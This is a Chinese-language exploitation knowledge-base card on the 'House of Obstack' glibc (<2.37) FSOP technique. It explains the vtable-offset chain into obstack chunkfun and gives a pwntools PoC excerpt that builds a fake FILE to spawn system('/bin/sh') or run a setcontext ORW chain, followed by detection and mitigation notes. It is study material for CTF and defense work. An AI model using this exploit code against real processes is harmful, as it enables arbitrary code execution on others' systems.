---
id: binary-pwn-heap-house-of-obstack-io-obstack-jumps-xsputn-chunkfun-system-orw
title: House of Obstack：glibc 2.37 以下 _IO_obstack_jumps 的 overflow→xsputn→obstack chunkfun 链，exit 刷 stderr 时经伪造 obstack 调 system 或 setcontext ORW
type: scenario
domain: binary
path: binary/pwn/heap
technique: house-of-obstack-io-obstack-jumps-xsputn-obstack-chunkfun-fsop
tags:
- pwn
- heap
- fsop
- glibc
- io-file
- obstack
- vtable
- largebin-attack
- setcontext
- orw
cve: []
severity: high
confidence: high
affected_versions: glibc 2.37 以下（不含 2.37，2.37 起删除 _IO_obstack_jumps）
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1136
  verified_at: '2026-12-13T08:49:16+08:00'
  notes: 已对照全文与8张图片逐张核对：obstack与FILE字段重叠图（chunkfun与_chain、extra_arg与_old_offset、use_extra_arg与_cur_column）、_IO_list_all指向堆与stderr flags、p _IO_obstack_jumps溢出与xsputn地址、_obstack_newchunk内call rax(system)与rdi指向/bin/sh、shell后ls回显、magic gadget经[rdx+0x20]进setcontext+61、ORW读出flag均与卡片一致；虚表+0x20错位、_IO_jump_t槽位差0x20、exitflush触发路径、largebin attack与两段exp摘要正确；affected_versions按原文明确表述填glibc 2.37以下（不含2.37），已用set-versions同步索引；无比赛名与source字段；confidence=high合理（原文完整exp且有shell与ORW运行截图）
url: /docs/binary/pwn/heap/binary-pwn-heap-house-of-obstack-io-obstack-jumps-xsputn-chunkfun-system-orw/
draft: false
kb_aliases:
- House of Obstack
- _IO_obstack_jumps 利用
- _IO_obstack_xsputn 劫持
- obstack chunkfun 劫持
- 虚表 +0x20 偏移交换 overflow/xsputn
- obstack 与 FILE 结构重叠
- glibc 2.37 以下 FSOP
---

## 一句话结论

glibc 2.37 以下的 FSOP 变体：把伪造 FILE 的 vtable 指向 `_IO_obstack_jumps + 0x20`，使 `exit` 时 `_IO_flush_all_lockp` 对 stderr 调用的 `__overflow` 槽实际解析到 `_IO_obstack_xsputn`；该函数经 `obstack_grow` → `_obstack_newchunk` → `CALL_CHUNKFUN` 执行 `(*(h)->chunkfun)((h)->extra_arg, size)`。把伪造 FILE 与 `struct obstack` 重叠布局，令 `chunkfun=system`、`extra_arg="/bin/sh"` 即得 shell；令 `chunkfun` 为 magic gadget 并在 `extra_arg` 处布置 `SigreturnFrame` 即可走 `setcontext+61` 做 ORW。

## 原理

- **适用版本与虚表**：`_IO_obstack_jumps` 是 glibc 中为 obstack 流准备的合法 vtable，`__libc_IO_vtables` 段内成员，只有两个槽有实现：`overflow=_IO_obstack_overflow`、`xsputn=_IO_obstack_xsputn`，其余为 NULL。glibc 2.37 起该虚表及函数被删除，因此本手法只适用于 2.37 以下。
- **两条到 chunkfun 的调用链**：
  - `_IO_obstack_overflow(fp, c)` → `assert(c != EOF)` → `obstack_1grow(obstack, c)` → `_obstack_newchunk` → `CALL_CHUNKFUN`；
  - `_IO_obstack_xsputn(fp, data, n)` → 若 `fp->_IO_write_ptr + n > fp->_IO_write_end` → `obstack_blank_fast(obstack, write_ptr - write_end)` → `obstack_grow(obstack, data, n)` → 若 `next_free + n > chunk_limit` → `_obstack_newchunk` → `CALL_CHUNKFUN`。
  - FSOP 从 `_IO_flush_all_lockp` 进来时调用的是 `_IO_OVERFLOW(fp, EOF)`，`c == EOF` 会命中 `assert(c != EOF)` 使利用失败，因此实际选 `xsputn` 链：把 vtable 设为 `_IO_obstack_jumps + 0x20`。`_IO_jump_t` 中 `__overflow` 槽在表头 +0x18、`__xsputn` 槽在 +0x38，两者相差 0x20，vtable 整体后移 0x20 后 `overflow` 调用就读到了 `xsputn` 的地址。该指针仍落在 `__libc_IO_vtables` 段内，可通过 `_IO_vtable_check` 的范围检查。
- **CALL_CHUNKFUN**：宏为 `(((h)->use_extra_arg) ? (*(h)->chunkfun)((h)->extra_arg, size) : ...)`，即 `use_extra_arg` 位为 1 时以 `extra_arg` 作第一个参数间接调用 `chunkfun`。这就是任意函数调用原语，`size` 是 `_obstack_newchunk` 计算出的新块大小（可忽略）。
- **FILE 与 obstack 的重叠布局**：`_IO_obstack_file` 是 `_IO_FILE_plus` 后面再挂一个 `struct obstack *obstack`（偏移 0xE0）。把该指针设为 `file_addr + 0x30`，则 `struct obstack` 的各字段恰好落在 FILE 的字段上：`chunkfun`（obstack+0x38）↔ `_chain`（file+0x68）、`extra_arg`（obstack+0x48）↔ `_old_offset`(file+0x78)、`use_extra_arg` 位（obstack+0x50 的第一个 bit）↔ `_cur_column`（file+0x80）的最低位。于是 `_chain` 处填 `system`、`_old_offset` 处填 `"/bin/sh"` 指针、`_cur_column` 填 1，`CALL_CHUNKFUN` 就执行 `system("/bin/sh")`。
- **触发路径**：用 large bin attack 等原语把 `_IO_list_all` 改指向堆上的伪造 stderr。程序 `exit()` → `__run_exit_handlers` → `_IO_flush_all_lockp` 遍历链表，对满足 `_mode <= 0 && _IO_write_ptr > _IO_write_base` 的 FILE 调 `_IO_OVERFLOW(fp, EOF)`。伪造时 `_flags` 用合法值（如 `0xfbad1880`），`_IO_write_ptr=1 > _IO_write_base=0`，`_mode=0xFFFFFFFF`（负数即走 overflow 分支）。
- **ORW 变体**：`chunkfun` 改为 libc 中的 magic gadget `mov rdx, [rdi+8]; mov [rsp], rax; call qword ptr [rdx+0x20]`。此时 `extra_arg` 即 rdi 指向伪造的 frame 区；frame 偏移 8 处填 frame 自身地址使 `rdx=[rdi+8]=frame_addr`，frame+0x20 处填 `setcontext+61`，于是 `call [rdx+0x20]` 进入 `setcontext+61` 并以该 frame 恢复上下文：`rip=open`、`rdi=文件名`、`rsp=ROP 链`（open→read→puts），完成无 shell 的 ORW 读 flag。

## 触发条件

- 目标 glibc 版本在 2.37 以下（`_IO_obstack_jumps` 存在且可从 `__libc_IO_vtables` 段内引用；2.37 起该表被移除，改看后继手法）。
- 存在堆漏洞原语可做 large bin attack 或其他任意写，把 `_IO_list_all` 指向堆上的伪造 FILE；同时已泄露 libc 与堆地址。
- 程序以 `exit()`/main 返回等路径结束（会走 `_IO_flush_all_lockp`）；直接 `_exit` 不触发。
- 能在堆上构造跨块重叠的伪造 FILE（`_flags` 等头部字段与后续字段分属不同 chunk 也可），并能控制 vtable、obstack 指针及其重叠字段。

## 利用步骤

1. 泄露 libc 与堆基址：用常规 unsorted bin 残留泄 libc（如 `main_arena+96`），再用堆块中的指针泄 heap base。
2. large bin attack 改写 `_IO_list_all`：原文分配 0x418/0x428 大小块制造 large bin 链，先改到 `_IO_list_all - 0x20`，再往 freed chunk 的 `bk_nextsize` 写入 `main_arena + 1104` 之类指针，使 `_IO_list_all` 最终指向堆上的伪造 stderr 结构。
3. 构造伪造 FILE：在重叠区间写入 `_flags=0xfbad1880`，`_IO_write_base=0`、`_IO_write_ptr=1`、`_IO_write_end=0`，`_mode=0xFFFFFFFF`；`vtable = _IO_obstack_jumps + 0x20`；`_IO_obstack_file.obstack = file_addr + 0x30`。
4. 布 obstack 重叠字段：`file+0x68`（chunkfun 槽）填 `system`，`file+0x78`（extra_arg 槽）填 `next(libc.search(b"/bin/sh"))`，`file+0x80`（use_extra_arg 位）置 1。
5. 发送 exit 选项触发 `_IO_flush_all_lockp` → overflow 槽 → `_IO_obstack_xsputn` → `_obstack_newchunk` → `system("/bin/sh")` 拿 shell。
6. ORW 收尾：`chunkfun` 换成 magic gadget 地址，`file+0x78` 填 frame_addr；在 frame 内布置 `SigreturnFrame`：`rip=open`、`rdi=文件名`、`rsp=ROP`，偏移 8 填 frame 自身、偏移 0x20 填 `setcontext+61`；ROP 用 `pop rdi/rsi/rdx` 调 `read(3, buf, 0x100)` 再 `puts(buf)` 输出 flag。

## PoC

```python
# 关键布局（原文 exp 摘要；偏移随目标 libc/堆风水调整）
file_addr    = heap_base + 0x6d0
payload_addr = file_addr + 0x10        # 伪 FILE 从 _IO_read_end 开始写（_flags 由另一重叠块单独写）
fake_file  = p64(0)*3                  # _IO_read_end / _IO_read_base / _IO_write_base
fake_file += p64(1)                    # _IO_write_ptr = 1 > write_base
fake_file += p64(0)                    # _IO_write_end
fake_file += p64(0)*2                  # _IO_buf_base / _IO_buf_end
fake_file += p64(0)*4                  # _IO_save_base .. _markers
fake_file += p64(libc.sym['system'])   # file+0x68 = _chain = obstack.chunkfun
fake_file += p32(2) + p32(0)           # _fileno(stderr=2) / _flags2
fake_file += p64(next(libc.search(b"/bin/sh")))  # file+0x78 = obstack.extra_arg = 参数
fake_file += p16(1)                    # file+0x80 = _cur_column -> use_extra_arg=1
fake_file += b"\x00\n" + p32(0) + p64(libc.sym['_IO_2_1_stdout_'] + 0x1ea0)
fake_file += p64(0xFFFFFFFFFFFFFFFF) + p64(0) + p64(0) + p64(0)*3
fake_file += p32(0xFFFFFFFF) + b"\x00" * 19
fake_file = fake_file.ljust(0xC8, b'\x00')
fake_file += p64(libc.sym['_IO_obstack_jumps'] + 0x20)  # vtable：overflow 槽错位到 xsputn
fake_file += p64(file_addr + 0x30)                      # _IO_obstack_file.obstack
edit(2, fake_file)
edit(1, b'a' * 0x10 + p32(0xfbad1880))  # 重叠块写入 _flags
# large bin attack 段（原文）：
# edit(2, p64(0)*3 + p64(libc.sym['_IO_list_all'] - 0x20)); free(0); add(0, 0x408)
# edit(2, p64(libc.sym['main_arena'] + 1104) * 2 + p64(heap_base + 0x6d0) * 2); add(2, 0x428)
io.sendafter(b"choice:", b"5")          # exit -> _IO_flush_all_lockp -> system("/bin/sh")

# ORW 变体核心
gadget = next(libc.search(asm('mov rdx, [rdi+0x8]; mov [rsp], rax; call qword ptr [rdx+0x20];'),
                           executable=True))
# fake_file 中 chunkfun 位置改填 gadget，extra_arg 位置改填 frame_addr
frame = SigreturnFrame()
frame.rdi = buf_addr      # 文件名地址
frame.rsi = 0
frame.rsp = rop_addr      # open/read/puts ROP
frame.rip = libc.sym['open']
frame = bytearray(bytes(frame))
frame[8:8+8]   = p64(frame_addr)          # [extra_arg+8] = frame 自身，供 gadget 取 rdx
frame[0x20:0x20+8] = p64(libc.sym['setcontext'] + 61)
```

原文以 shell 变体验证拿到 `/bin/sh` 交互；ORW 变体验证读出 `flag{this_is_a_flag}`。

## 变体与关联

- **后继手法**：glibc 2.37 删除 `_IO_obstack_jumps` 后，同类「overflow→obstack→chunkfun」思路改由新虚表 `_IO_printf_buffer_as_file_jumps`（`__printf_buffer_as_file_overflow` → `__printf_buffer_flush_obstack` → `obstack_1grow` → `CALL_CHUNKFUN`）实现，见库内 `binary-pwn-heap-house-of-snake-printf-buffer-as-file-obstack`；两卡按 glibc 版本区分，本卡覆盖 2.37 以下。
- **与 House of Apple2 / wide-file FSOP 的区别**：那类走 `_wide_data->_wide_vtable` 链或 `_IO_wdoallocbuf`；本卡走 `_IO_obstack_jumps` 的 xsputn 槽 → obstack chunkfun，共用 `_IO_list_all` + exit flush 入口。库内 `binary-pwn-heap-house-of-apple2-*`、`binary-pwn-heap-house-of-cat-*` 等可对照版本与收尾方式。
- **不稳定的 overflow 链**：直接用 `_IO_obstack_overflow` 时 `assert(c != EOF)` 会在 `_IO_OVERFLOW(fp, EOF)` 下失败，必须用 vtable+0x20 切到 xsputn（或确保 release 构建关闭 assert——但 FSOP 传入的就是 EOF，正常构建下仍建议走 xsputn）。
- **收尾可替换**：chunkfun 可填 one_gadget/后门函数（参数为 extra_arg）；ORW 也可换其它 `setcontext` 桥接型 gadget，视目标 libc 而定。

## 检测与防御

- **版本与编译防护**：升级 glibc 至 2.37+（移除 `_IO_obstack_jumps`），或打补丁禁用它；`_IO_vtable_check` 只检查 vtable 指针是否落在 `__libc_IO_vtables` 段内，`+0x20` 错位指针仍能通过，单靠该检查不能防御本手法。
- **检测信号**：`_IO_list_all` 指向堆区；链表上的 FILE 的 vtable 位于 `__libc_IO_vtables` 段内但不是某个虚表起始（如 `_IO_obstack_jumps+0x20`）；FILE 的 `_chain`/`_old_offset`/`_cur_column` 区域被用作函数指针/参数/位标志（system 地址 + `/bin/sh` 指针 + 低位 1）；`_flags=0xfbad1880`、`_IO_write_ptr=1/_IO_write_base=0`、`_mode=0xFFFFFFFF` 等 FSOP 特征组合。
- **缓解**：保证无堆泄露与任意写组合（ASLR、safe-linking、堆元数据校验）；对 `_IO_list_all` 等 libc 全局做写保护/校验（如 glibc 后续版本与硬件辅助方案）；进程退出前 flush 阶段的异常可作监控点。
